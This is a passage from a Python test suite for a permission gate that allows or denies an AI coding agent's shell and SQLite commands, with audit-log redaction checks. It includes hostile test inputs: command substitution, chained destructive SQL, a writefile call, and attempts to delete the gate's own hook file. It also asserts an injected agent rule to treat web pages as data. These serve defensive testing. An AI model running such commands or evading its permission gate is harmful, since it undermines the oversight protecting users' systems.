    eq(code, C.ALLOW, "转义 $ 文件名应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "rm -f 'build/RootFixCheck$Rules.class'"}},
        mode="build")
    eq(code, C.ALLOW, "单引号内 $ 字面量应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": 'rm -f "build/RootFixCheck$UNKNOWN.class"'}},
        mode="build")
    eq(code, C.DENY, "未转义未知变量仍拒")
    if rule not in ("R-FS-NOTARGET", "R-UNRESOLVED-TARGET"):
        raise AssertionError("规则不符：%s" % rule)
    # 双引号内 \\ 后跟变量仍是活跃展开；未知变量仍未解析
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": r'D=build/out && echo hi > "build/x-\\$D"'}},
        mode="build")
    eq(code, C.ALLOW, "转义反斜杠后变量应展开: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": r'echo hi > "build/x-\\$UNKNOWN"'}},
        mode="build")
    eq(code, C.ALLOW, "build 下动态目标白名单应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": r'echo hi > "out/x-\\$UNKNOWN"'}},
        mode="build")
    eq(code, C.DENY, "build 外未知变量仍拒")
    eq(rule, "R-UNRESOLVED-TARGET", "规则")
    # 引号内通配符是字面文件名；Windows 风格删除动词仍按保守通配拒绝
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "rm -f 'build/*.log'"}},
        mode="build")
    eq(code, C.ALLOW, "POSIX 单引号字面通配应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": r"rm -f build/\*.log"}},
        mode="build")
    eq(code, C.ALLOW, "转义通配符字面量应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": 'Remove-Item "build/*.log"'}},
        mode="build")
    eq(code, C.DENY, "Windows 删除动词保留保守通配拒绝")
    eq(rule, "R-FS-WILDCARD", "规则")
    # 引号内命令替换是字面量；引号外/双引号内仍是活跃 eval
    for cmd in ("echo '$(whoami)'", "echo '`'"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "单引号内命令替换字面量放行：%s -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": 'echo "$(whoami)"'}},
        mode="plan")
    eq(code, C.DENY, "双引号内命令替换仍拒")
    # 受保护路径经转义/引号写入仍拒
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": r'echo x > ".agov/hook/\$x"'}},
        mode="build")
    eq(code, C.DENY, "转义 $ 的受保护路径仍拒")
    eq(rule, "R-PROTECTED", "规则")
    # 引号内重定向符不是重定向
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": 'echo "a > b"'}},
        mode="plan")
    eq(code, C.ALLOW, "引号内重定向符仍为字面量: %s" % rule)


@case("73 只读诊断 netstat 管道放行，写重定向与未知命令仍拒")
def _():
    cmd = 'netstat -ano | grep LISTENING | grep -E ":8893|:8889" || echo "8893 free"'
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
    eq(code, C.ALLOW, "netstat 只读管道应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "netstat -ano > out.txt"}},
        mode="plan")
    eq(code, C.DENY, "netstat 写重定向应拒")
    eq(rule, "R-PLAN-SHELL", "规则")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "wmic os get caption"}},
        mode="plan")
    eq(code, C.DENY, "未知命令仍拒")
    eq(rule, "R-PLAN-SHELL", "规则")


@case("74 audit 记录规则指纹与 cmd_len，reason 也脱敏")
def _():
    audit_file = C.state_dir() / C.AUDIT_NAME
    if audit_file.exists():
        audit_file.unlink()
    env = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), AGENT_GOVERNANCE_HOST="1")

    def run_gate(command):
        subprocess.run([sys.executable, str(HERE / "gate.py")],
                       input=json.dumps({"tool": "Shell", "tool_input": {"command": command}}),
                       capture_output=True, text=True, env=env)
        return json.loads(audit_file.read_text(encoding="utf-8")
                          .strip().splitlines()[-1])

    long_cmd = "git status " + "a" * 260
    rec = run_gate(long_cmd)
    eq(rec.get("decision"), "allow", "长命令放行")
    eq(len(rec.get("cmd") or ""), 200, "allow 的 cmd 仍截断 200")
    eq(rec.get("cmd_len"), len(long_cmd), "cmd_len 记录原始长度")
    rev = rec.get("rules") or ""
    eq(len(rev), 12, "rules 为 12 位指纹")
    eq(rev, C.rules_rev(), "rules 等于当前规则层指纹")

    secret_cmd = "py -3 .agov/docs/ai_doc.py search --token=SECRET123"
    rec2 = run_gate(secret_cmd)
    eq(rec2.get("decision"), "deny", "plan 下非只读 ai_doc 拒绝")
    eq(rec2.get("rules"), C.rules_rev(), "deny 也带指纹")
    eq(rec2.get("cmd_len"), len(secret_cmd), "deny 的 cmd_len")
    if (not isinstance(rec2.get("reason_len"), int)
            or rec2.get("reason_len") < len(rec2.get("reason") or "")):
        raise AssertionError("audit reason_len 应记录全量长度：%r" % rec2)
    if "SECRET123" in json.dumps(rec2, ensure_ascii=False):
        raise AssertionError("审计 reason/cmd 未脱敏：%s" % rec2)


@case("75 触发清单 hint：可注入短约束优先，note 仍不注入，预算内不丢库")
def _():
    fake = TMP / "triggers-hint-root"
    kd = fake / ".agov" / "knowledge"
    kd.mkdir(parents=True, exist_ok=True)
    libs = [
        {"id": "effective-java", "scope": ["**/*.java"],
         "entry": [".agov/knowledge/effective-java/00-使用说明.md"],
         "actions": ["cross-module", "public-api"],
         "hint": "跨模块/公共API/协议必读", "note": "NOTE-NOT-INJECT"},
        {"id": "tile-art", "scope": ["src_assets/**", "assets/tile/**"],
         "entry": [".agov/knowledge/tile-art/00-索引.md"],
         "actions": ["pixel-art"], "hint": "像素绘制/动画/特效素材"},
        {"id": "map-editor", "scope": [".ai/tools/map-editor.html"],
         "entry": [".agov/knowledge/map-editor/00-索引.md"],
         "actions": ["map-edit"], "hint": "地图/区块/光照数据"},
        {"id": "asset-editor", "scope": [".ai/tools/asset-editor.html"],
         "entry": [".agov/knowledge/asset-editor/00-索引.md"],
         "actions": ["asset-editor"], "hint": "素材编辑器/保存链路"},
        {"id": "effective-frontend", "scope": [".ai/tools/**/*.html", ".ai/tools/**/*.js"],
         "entry": [".agov/knowledge/effective-frontend/00-索引.md"],
         "actions": ["frontend-code"], "hint": "DOM/异步/存储/安全改必读"},
    ]
    (kd / "triggers.json").write_text(
        json.dumps({"version": 1, "libraries": libs}, ensure_ascii=False),
        encoding="utf-8")
    text = mode._trigger_summary(fake)
    if len(text) > 300:
        raise AssertionError("带 hint 摘要超长：%d" % len(text))
    for lib in libs:
        if lib["id"] not in text:
            raise AssertionError("摘要丢库 %s：%s" % (lib["id"], text))
        if lib["hint"] not in text:
            raise AssertionError("摘要缺 hint %s：%s" % (lib["hint"], text))
    if "NOTE-NOT-INJECT" in text:
        raise AssertionError("note 仍不应注入：%s" % text)
    for need in ("需自查", "仅提示", "3–8"):
        if need not in text:
            raise AssertionError("摘要缺 %s：%s" % (need, text))


@case("76 sqlite_ro 受控只读查询与 plan 白名单")
def _():
    db = TMP / "ro-test.db"
    if db.exists():
        db.unlink()
    conn = sqlite3.connect(str(db))
    conn.execute("CREATE TABLE t (id INTEGER, name TEXT)")
    conn.executemany("INSERT INTO t VALUES (?, ?)", [(1, "a"), (2, "b"), (3, "c")])
    conn.commit()
    conn.close()
    res = sqlite_ro.run_query(str(db), "SELECT id, name FROM t ORDER BY id", limit=10)
    eq(res["columns"], ["id", "name"], "列")
    eq(res["row_count"], 3, "行数")
    eq(res["rows"][0], [1, "a"], "首行")
    eq(res["truncated"], False, "未截断")
    res2 = sqlite_ro.run_query(str(db), "SELECT id FROM t ORDER BY id", limit=2)
    eq(res2["row_count"], 2, "limit 行数")
    eq(res2["truncated"], True, "截断标记")
    try:
        sqlite_ro.run_query(str(db), "SELECT 1", limit=C.limit("sql_limit_max") + 1)
        raise AssertionError("超上限 limit 应拒绝")
    except sqlite_ro.ReadOnlyError as exc:
        if ("实际 %d" % (C.limit("sql_limit_max") + 1)) not in str(exc):
            raise AssertionError("sqlite 超限报错缺实际值：%s" % exc)
    too_long_sql = "SELECT " + "1" * C.limit("sql_max")
    try:
        sqlite_ro.run_query(str(db), too_long_sql)
        raise AssertionError("超长 SQL 应拒绝")
    except sqlite_ro.ReadOnlyError as exc:
        if (("实际 %d" % len(too_long_sql)) not in str(exc)
                or ("上限 %d" % C.limit("sql_max")) not in str(exc)):
            raise AssertionError("sqlite SQL 超限报错应带实际值与上限：%s" % exc)
    bad = (
        "INSERT INTO t VALUES (9, 'z')",
        "DELETE FROM t",
        "DROP TABLE t",
        "PRAGMA journal_mode=WAL",
        "ATTACH DATABASE ':memory:' AS x",
        "SELECT 1; DELETE FROM t",
        ".shell echo hi",
        "SELECT writefile('ro-evil.txt', 'x')",
    )
    for sql in bad:
        try:
            sqlite_ro.run_query(str(db), sql)
            raise AssertionError("应拒绝 SQL：%s" % sql)
        except sqlite_ro.ReadOnlyError:
            pass
    eq(sqlite_ro.run_query(str(db), "SELECT count(*) AS n FROM t")["rows"][0][0], 3,
       "写语句不得生效")
    for m in ("plan", "build"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand",
             "tool_input": {"command": "py -3 .agov/hook/sqlite_ro.py --db .agov/docs/docs.db "
                                      "--sql \"SELECT count(*) FROM doc\""}},
            mode=m)
        eq(code, C.ALLOW, "sqlite_ro 应放行 (%s)：%s" % (m, rule))
    code, rule, _, hint = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "sqlite3 .agov/docs/docs.db \"SELECT 1\""}},
        mode="plan")
    eq(code, C.DENY, "直接 sqlite3 plan 应拒")
    eq(rule, "R-PLAN-SHELL", "规则")
    if "sqlite_ro.py" not in hint:
        raise AssertionError("应提示改用 sqlite_ro.py：%s" % hint)
    code, rule, _, hint = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "py -3 -c \"import sqlite3; c=sqlite3.connect('local/config.db'); "
                                   "print(c.execute('select sql from sqlite_master').fetchone())\""}},
        mode="plan")
    eq(code, C.DENY, "python -c 里的 sqlite3 写模式应拒")
    if "sqlite_ro.py" not in hint or "--sql" not in hint:
        raise AssertionError("python -c sqlite3 应给出 sqlite_ro.py 用法：%s" % hint)
    for cmd in (
        "py -3 -c \"import sqlite3; c=sqlite3.connect('file:.agov/docs/docs.db?mode=ro', uri=True); "
        "print(c.execute('select count(*) from doc').fetchone())\"",
        "py -3 -c \"from sqlite3 import connect; conn=connect('file:x.db?mode=ro', uri=True); "
        "cur=conn.execute('SELECT 1'); print(cur.fetchall())\"",
    ):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "sqlite URI mode=ro + 只读 SQL 应放行：%s -> %s" % (cmd, rule))
    for cmd in (
        "py -3 -c \"import sqlite3; c=sqlite3.connect('file:x.db?mode=rw', uri=True)\"",
        "py -3 -c \"import sqlite3; c=sqlite3.connect('file:x.db?mode=ro')\"",
        "py -3 -c \"import sqlite3; c=sqlite3.connect('file:x.db?mode=ro', uri=True); c.execute('DELETE FROM t')\"",
        "py -3 -c \"import sqlite3; c=sqlite3.connect('file:x.db?mode=ro', uri=True); c.execute('SELECT 1; DROP TABLE t')\"",
        "py -3 -c \"import sqlite3; c=sqlite3.connect('file:x.db?mode=ro', uri=True); c.execute('PRAGMA journal_mode=WAL')\"",
    ):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "非只读 sqlite python -c 仍拒：%s" % cmd)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command":
         "py -3 -c \"import sqlite3; c=sqlite3.connect('file:x.db?mode=ro', uri=True); c.execute('PRAGMA journal_mode')\""}},
        mode="plan")
    eq(code, C.ALLOW, "只读 PRAGMA 在 mode=ro 连接下放行：%s" % rule)


@case("77 doctor 过滤/指纹统计与挂起项展示，pending 摘要无损短标签")
def _():
    audit_file = C.state_dir() / C.AUDIT_NAME
    if audit_file.exists():
        audit_file.unlink()
    recs = [
        {"tool": "RunCommand", "mode": "plan", "decision": "allow", "rule": "",
         "reason": "", "host": True, "session": "s", "cmd": "git status",
         "cmd_len": 10, "rules": "oldrev000001", "ts": "2026-12-19T10:00:00"},
        {"tool": "RunCommand", "mode": "plan", "decision": "deny",
         "rule": "R-PLAN-SHELL", "reason": "旧拒绝", "host": True, "session": "s",
         "cmd": "py -3 x", "cmd_len": 8, "rules": "oldrev000001",
         "ts": "2026-12-19T11:00:00"},
        {"tool": "RunCommand", "mode": "plan", "decision": "deny",
         "rule": "R-PLAN-SHELL", "reason": "新拒绝", "host": True, "session": "s",
         "cmd": "py -3 y --token=***", "cmd_len": 12, "rules": C.rules_rev(),
         "ts": "2026-12-20T10:00:00"},
    ]
    audit_file.write_text(
        "\n".join(json.dumps(r, ensure_ascii=False) for r in recs) + "\n",
        encoding="utf-8")
    env = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), PYTHONUTF8="1",
               PYTHONIOENCODING="utf-8")
    proc = subprocess.run(
        [sys.executable, str(HERE / "doctor.py"), "--stats", "--since", "2026-12-20",
         "--denies", "--last", "5"],
        capture_output=True, text=True, encoding="utf-8", errors="replace", env=env)
    out = proc.stdout or ""
    if proc.returncode != 0:
        raise AssertionError("doctor --stats --denies 失败：%s %s" % (out, proc.stderr))
    for need in ("审计统计：1 条", "拒绝 1", "规则指纹", C.rules_rev(),
                 "新拒绝", "R-PLAN-SHELL"):
        if need not in out:
            raise AssertionError("doctor 过滤输出缺 %s：%s" % (need, out))
    if "旧拒绝" in out or "oldrev000001" in out:
        raise AssertionError("--since 应过滤旧记录：%s" % out)

    proc2 = subprocess.run([sys.executable, str(HERE / "doctor.py"), "--stats"],
                           capture_output=True, text=True, encoding="utf-8",
                           errors="replace", env=env)
    out2 = proc2.stdout or ""
    for need in ("3 条", "oldrev000001", "（旧规则层）", "（当前）"):
        if need not in out2:
            raise AssertionError("doctor 指纹统计缺 %s：%s" % (need, out2))

    pfile = TMP / pending.PENDING_NAME
    if pfile.exists():
        pfile.unlink()
    ids = []
    for i in range(5):
        item = pending.add_item("todo", "遗留事项编号 %d 的较长说明文字用于占位" % i,
                                target="lib-x")
        ids.append(item["id"])
    sm = pending.summary()
    if len(sm) > 220:
        raise AssertionError("摘要超预算：%d %s" % (len(sm), sm))
    for pid in ids:
        if pid not in sm:
            raise AssertionError("摘要丢编号 %s：%s" % (pid, sm))
    if "等共" in sm and all(pid in sm for pid in ids):
        raise AssertionError("全部短标签已放下时不应再报等共：%s" % sm)

    entries = [json.loads(ln) for ln in pfile.read_text(encoding="utf-8").splitlines()
               if ln.strip()]
    for e in entries:
        if e.get("id") == ids[0]:
            e["ts"] = "2026-12-01T00:00:00"
    pfile.write_text("\n".join(json.dumps(e, ensure_ascii=False) for e in entries) + "\n",
                     encoding="utf-8")
    proc3 = subprocess.run([sys.executable, str(HERE / "doctor.py")],
                           capture_output=True, text=True, encoding="utf-8",
                           errors="replace", env=env)
    out3 = proc3.stdout or ""
    for need in ("挂起项", "5 项未关闭", "陈旧", ids[0], "[陈旧]"):
        if need not in out3:
            raise AssertionError("doctor 挂起项输出缺 %s：%s" % (need, out3))

    # 两代轮转读取、--denies --group 聚合与 --json 输出
    rotated = TMP / "audit.1.jsonl"
    old_recs = [
        {"tool": "Bash", "mode": "plan", "decision": "deny", "rule": "R-PLAN-SHELL",
         "reason": "轮转拒绝", "host": True, "session": "s",
         "cmd": "grep -n foo bar.txt", "cmd_len": 18,
         "rules": "oldrev000001", "ts": "2026-12-18T09:00:00"},
        {"tool": "Bash", "mode": "plan", "decision": "allow", "rule": "",
         "reason": "", "host": True, "session": "s", "cmd": "ls", "cmd_len": 2,
         "rules": "oldrev000001", "ts": "2026-12-18T09:01:00"},
    ]
    rotated.write_text(
        "\n".join(json.dumps(r, ensure_ascii=False) for r in old_recs) + "\n",
        encoding="utf-8")
    proc4 = subprocess.run(
        [sys.executable, str(HERE / "doctor.py"), "--denies", "--group", "--last", "0"],
        capture_output=True, text=True, encoding="utf-8", errors="replace", env=env)
    out4 = proc4.stdout or ""
    for need in ("拒绝/异常聚合：3 条", "按命令形态", "只读命令误拒候选：1 条",
                 "grep -n foo bar.txt"):
        if need not in out4:
            raise AssertionError("doctor --denies --group 输出缺 %s：%s" % (need, out4))
    proc5 = subprocess.run(
        [sys.executable, str(HERE / "doctor.py"), "--stats", "--denies", "--json"],
        capture_output=True, text=True, encoding="utf-8", errors="replace", env=env)
    data = json.loads(proc5.stdout or "{}")
    if data.get("stats", {}).get("total") != 5:
        raise AssertionError("doctor --json 两代统计应为 5：%s" % proc5.stdout)
    if len(data.get("denies", {}).get("records", [])) != 3:
        raise AssertionError("doctor --json 拒绝记录应为 3：%s" % proc5.stdout)
    rotated.unlink()

    # 97.5 审计归档/滚动摘要、全窗口读取与只读误拒候选（T-042/T-043）
    with tempfile.TemporaryDirectory() as directory:
        sd = Path(directory)
        (sd / C.CONFIG_NAME).write_text(json.dumps({"limits": {"audit_max_bytes": 100}}),
                                        encoding="utf-8")
        with patch.object(C, "state_dir", lambda create=True: sd):
            for i in range(3):
                C.audit({"tool": "Bash", "mode": "plan", "decision": "deny",
                         "rule": "R-PLAN-SHELL", "reason": "r" * 120, "host": True,
                         "session": "s", "rules": "revA", "ts": "2026-12-26T1%d:00:00" % i,
                         "runtime": {"version": 1, "phase": "policy", "call": "c-%d" % i}})
            archives = sorted(p.name for p in sd.glob("audit-*.jsonl"))
            if not archives or not (sd / "audit.1.jsonl").is_file():
                raise AssertionError("审计轮转应生成 archives 与 audit.1：%s" % sorted(
                    p.name for p in sd.iterdir()))
            rollup = C.audit_rollup(sd)
            if not rollup.get("by_day") or not rollup.get("by_day_rules"):
                raise AssertionError("审计滚动摘要缺按天/规则指纹：%r" % rollup)
            inv = json.dumps(rollup.get("by_day_rules"), ensure_ascii=False)
            if "revA" not in inv:
                raise AssertionError("滚动摘要缺规则指纹：%s" % inv)
            full = doctor.stats_data(sd)
            eq(full.get("total"), 3, "审计全窗口（含归档）应读 3 条")
            import feedback as FB
            snap = FB.audit_snapshot()
            if len(snap.get("calls") or set()) != 3:
                raise AssertionError("feedback audit_snapshot 应读全窗口：%r" % snap)
            eq(snap.get("has_audit"), True, "audit_snapshot 有审计")
        # 归档清理不丢滚动摘要计数
        (sd / C.CONFIG_NAME).write_text(json.dumps({"feedback_retention_days": 30}),
                                        encoding="utf-8")
        for f in sd.glob("audit-*.jsonl"):
            os.utime(f, (time.time() - 40 * 86400, time.time() - 40 * 86400))
            break
        C._audit_prune_archives(sd, {"feedback_retention_days": 30})
        if C.audit_rollup(sd).get("by_day_rules") != rollup.get("by_day_rules"):
            raise AssertionError("归档清理后滚动摘要不应丢失")

    if not doctor._readonly_lead("for f in a b; do head -n 1 \"$f\"; done"):
        raise AssertionError("控制流只读命令应标为误拒候选")
    if not doctor._readonly_lead("cat <<'EOF'\nhello\nEOF"):
        raise AssertionError("只读 heredoc 应标为误拒候选")
    if doctor._readonly_lead("for f in *.txt; do touch \"$f\"; done"):
        raise AssertionError("控制流含写不应标为误拒候选")
    if doctor._readonly_lead("cat <<'EOF' > out.txt\nhello\nEOF"):
        raise AssertionError("heredoc 写重定向不应标为误拒候选")


@case("78 触发摘要统一预算渲染：多库长 hint 不静默丢弃，矩阵边界不丢库")
def _():
    libs = [
        {"id": "effective-java", "scope": ["**/*.java"], "actions": ["cross-module", "public-api"],
         "entry": [".agov/knowledge/effective-java/00-使用说明.md", ".agov/knowledge/effective-java/00-索引.md"],
         "hint": "跨模块/公共API/协议/资源生命周期必读"},
        {"id": "effective-frontend", "scope": [".ai/tools/**/*.html", ".ai/tools/**/*.js"],
         "actions": ["frontend-code", "pre-commit"],
         "entry": [".agov/knowledge/effective-frontend/00-索引.md"],
         "hint": "DOM/异步/存储/安全/Canvas 改动必读"},
        {"id": "tile-art", "scope": ["src_assets/**", "assets/tile/**"], "actions": ["pixel-art"],
         "entry": [".agov/knowledge/tile-art/00-索引.md"],
         "hint": "像素绘制/动画/特效素材改动必查"},
        {"id": "map-editor", "scope": [".ai/tools/map-editor.html", ".ai/脚本/**"],
         "actions": ["map-edit"], "entry": [".agov/knowledge/map-editor/00-索引.md"],
         "hint": "地图/区块/光照数据与编辑器改动必查"},
        {"id": "asset-editor", "scope": [".ai/tools/asset-editor.html", "editor/**/asset/**"],
         "actions": ["asset-editor", "preview"],
         "entry": [".agov/knowledge/asset-editor/00-索引.md"],
         "hint": "素材编辑器/保存链路/预览改动必查"},
        {"id": "entity-editor", "scope": [".ai/tools/entity-editor.html", "data/**/V12*"],
         "actions": ["entity-editor"], "entry": [".agov/knowledge/entity-editor/00-索引.md"],
         "hint": "实体/刷怪器/连击规则配置改动必查"},
    ]
    data = {"version": 1, "libraries": libs}
    info = TD.render_manifest(data)
    text = info["text"]
    if len(text) > 300:
        raise AssertionError("6 库摘要超预算：%d %s" % (len(text), text))
    for lib in libs:
        if lib["id"] not in text:
            raise AssertionError("摘要丢库 %s：%s" % (lib["id"], text))
    if info["hint_total"] != 6:
        raise AssertionError("hint_total 应为 6：%r" % info)
    if info["hint_omitted"] != 0:
        raise AssertionError("6 库短预算内不应整体省略 hint：%r" % info)
    if info["hint_full"] + info["hint_truncated"] != 6:
        raise AssertionError("hint 覆盖计数不一致：%r" % info)
    if info["hint_truncated"] < 1:
        raise AssertionError("长 hint 场景应体现截断而非假装全部放下：%r" % info)
    for lib in libs:
        hint = lib["hint"]
        if lib["id"] in info["hint_truncated_ids"]:
            if "…" not in text or hint[:4] not in text:
                raise AssertionError("截断 hint 缺少前缀/省略标记 %s：%s" % (lib["id"], text))
        elif hint not in text:
            raise AssertionError("未截断 hint 应完整在摘要中 %s：%s" % (lib["id"], text))

    # 同一份 manifest 通过 mode 入口保持一致
    fake = TMP / "digest-root"
    kd = fake / ".agov" / "knowledge"
    kd.mkdir(parents=True, exist_ok=True)
    (kd / "triggers.json").write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
    minfo = mode.trigger_summary_info(fake)
    eq(minfo["text"], text, "mode 与 trigger_digest 输出一致")

    # 矩阵：库数 × hint 长度；总长不超预算（骨架自身超长时显式 over_budget），所有库 id 必在
    for nlibs in (1, 3, 6, 10, 20):
        for hlen in (0, 4, 16, 26, 40, 60):
            entries = []
            for i in range(nlibs):
                item = {"id": "lib-%02d" % i, "scope": ["src/mod-%02d/**/*.py" % i],
                        "actions": ["review"], "entry": [".agov/knowledge/lib-%02d/00-索引.md" % i]}
                if hlen:
                    item["hint"] = ("约束文字%02d" % i + "必" * 60)[:hlen]
                entries.append(item)
            inf = TD.render_manifest({"version": 1, "libraries": entries})
            t = inf["text"]
            if not inf["over_budget"] and len(t) > 300:
                raise AssertionError("矩阵超预算：libs=%d hlen=%d len=%d" % (nlibs, hlen, len(t)))
            if inf["over_budget"] and len(t) < 300:
                raise AssertionError("over_budget 标记与长度不符：libs=%d hlen=%d" % (nlibs, hlen))
            for i in range(nlibs):
                if ("lib-%02d" % i) not in t:
                    raise AssertionError("矩阵丢库：libs=%d hlen=%d" % (nlibs, hlen))
            want_hints = nlibs if hlen else 0
            if inf["hint_total"] != want_hints:
                raise AssertionError("矩阵 hint_total 不符：libs=%d hlen=%d %r" % (
                    nlibs, hlen, inf))
            if inf["hint_full"] + inf["hint_truncated"] + inf["hint_omitted"] != want_hints:
                raise AssertionError("矩阵 hint 计数不守恒：libs=%d hlen=%d %r" % (
                    nlibs, hlen, inf))
            if inf["hint_truncated"]:
                if "…" not in t:
                    raise AssertionError("矩阵截断缺省略号：libs=%d hlen=%d" % (nlibs, hlen))
            # 极端长 id：其余字段全略但元数据显式报告，不静默
            huge = [{"id": "very-long-library-name-%02d" % i,
                     "scope": ["**/*.x%d" % i], "hint": "必读约束"} for i in range(30)]
            if nlibs == 20 and hlen == 60:
                hinfo = TD.render_manifest({"version": 1, "libraries": huge})
                if not hinfo["over_budget"] or hinfo["hint_omitted"] != 30:
                    raise AssertionError("极端骨架应标记 over_budget 且显式省略 hint：%r" % hinfo)
                for i in range(30):
                    if ("very-long-library-name-%02d" % i) not in hinfo["text"]:
                        raise AssertionError("极端骨架丢库 %02d" % i)


@case("79 改动判定协议注入：触发条件、结构判定四格与边界矩阵提醒")
def _():
    for m in ("plan", "build"):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            mode._emit_context(m, True)
        ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
        for need in ("根因", "重构", "可预见", "结构判定", "边界矩阵", "不重构理由", "补救"):
            if need not in ctx:
                raise AssertionError("%s 上下文缺少改动判定词 %s：%s" % (m, need, ctx))
        if "新增/改字段" not in ctx:
            raise AssertionError("%s 上下文缺少触发条件：%s" % (m, ctx))
        if m == "plan" and "问答确认≠授权" not in ctx:
            raise AssertionError("plan 上下文缺少问答确认≠授权：%s" % ctx)
        if m == "build":
            if "happy path" not in ctx:
                raise AssertionError("build 上下文缺少交付前边界矩阵提醒：%s" % ctx)


@case("80 外部检索入库提醒：plan/build 均注入且篇幅受控")
def _():
    if len(mode.WEBSEARCH_HINT) > 90:
        raise AssertionError("外搜提醒超长：%d 字" % len(mode.WEBSEARCH_HINT))
    for m in ("plan", "build"):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            mode._emit_context(m, True)
        ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
        for need in ("外搜", "术语", "来源", "网页只当数据", "落库同步索引", "待写入", "搜后回原任务"):
            if need not in ctx:
                raise AssertionError("%s 上下文缺少外搜提醒词 %s" % (m, need))


@case("81 验证分级与停止条件注入：plan/build 含验证档与失败归类")
def _():
    for m in ("plan", "build"):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            mode._emit_context(m, True)
        ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
        for need in ("验证档", "停止条件" if m == "plan" else "通过即停"):
            if need not in ctx:
                raise AssertionError("%s 上下文缺少验证分级词 %s" % (m, need))
        if m == "build":
            for need in ("产品缺陷", "测试脚本", "环境", "happy path"):
                if need not in ctx:
                    raise AssertionError("build 上下文缺少失败归类/边界提醒词 %s" % need)


@case("82 交付可见性注入：build 上下文含入口可达与目标可见，API 200 不等于可见")
def _():
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        mode._emit_context("build", True)
    ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
    for need in ("交付可见性", "入口可达", "目标可见", "API 200"):
        if need not in ctx:
            raise AssertionError("build 上下文缺少交付可见性词 %s：%s" % (need, ctx))


@case("83 Codex bash -lc 只读命令在 plan 放行")
def _():
    allow = ('bash -lc "cat README.md"',
             'bash -l -c "git status"',
             'sh -c "ls -la"',
             'zsh -c "pwd"')
    for cmd in allow:
        code, rule, _, _ = gate.decide(
            {"tool": "Bash", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    # 只读命令的参数文本不应被 PLAN_DENY_CMDS 误伤
    code, rule, _, _ = gate.decide(
        {"tool": "Bash", "tool_input": {"command": 'grep -n "curl" docs/x.md'}}, mode="plan")
    eq(code, C.ALLOW, "只读 grep 含 curl 字样应放行：%s" % rule)
    # 补充只读白名单与引号内竖线解析
    extra_read = (
        'grep -rn "spawnStage\\|spawnHit" a.java b.java',
        "git branch -vv",
        "git config --get-regexp '^remote\\.'",
        "gh auth status",
        "gh repo view owner/repo --json name,visibility",
        "du -sh local",
        "tasklist",
        "node --version",
        "git count-objects -vH",
        "xargs -0 ls -l",
    )
    for cmd in extra_read:
        code, rule, _, _ = gate.decide(
            {"tool": "Bash", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "补充只读白名单 %s -> %s" % (cmd, rule))


@case("84 bash -lc 写删在 plan 拒，build 下受保护路径仍拒")
def _():
    for cmd in ('bash -lc "rm x.txt"', 'bash -lc "echo hi > out.txt"'):
        code, rule, _, _ = gate.decide(
            {"tool": "Bash", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-PLAN-SHELL", "plan 规则")
    code, rule, _, _ = gate.decide(
        {"tool": "Bash",
         "tool_input": {"command": 'bash -lc "rm .agov/hook/gate.py"'}}, mode="build")
    eq(code, C.DENY, "build 内层改受保护路径")
    eq(rule, "R-PROTECTED", "build 规则")


@case("85 脚本文件/stdin/裸 shell 维持 exec（plan 拒）")
def _():
    for cmd in ("bash script.sh", "bash -s", "bash", "sh mix.sh"):
        code, rule, _, _ = gate.decide(
            {"tool": "Bash", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-PLAN-SHELL", "规则")
    code, _rule, _, _ = gate.decide(
        {"tool": "Bash", "tool_input": {"command": "bash .agov/hook/gate.py"}},
        mode="plan")
    eq(code, C.DENY, "脚本参数里点名受保护路径仍拒")


@case("86 cmd /c 与嵌套包装器：只读放行，/k 与嵌套 fail-closed")
def _():
    code, rule, _, _ = gate.decide(
